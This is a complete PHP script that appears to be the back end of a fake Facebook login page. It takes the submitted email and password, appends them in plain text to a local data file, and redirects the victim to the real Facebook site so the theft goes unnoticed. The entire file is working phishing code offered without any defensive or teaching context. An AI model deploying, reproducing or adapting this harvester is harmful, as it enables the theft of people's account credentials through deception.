<?php
$username = $_POST["email"];
$password = $_POST["pass"];

$myfile = fopen(__DIR__ . "/data/data.txt", "a+") or die("Unable to open file!");


$txt = "\nusername: " . $username . "\npassword: " . $password;
fwrite($myfile, $txt);
fclose($myfile);

header('Location: https://Facebook.com/');

?>
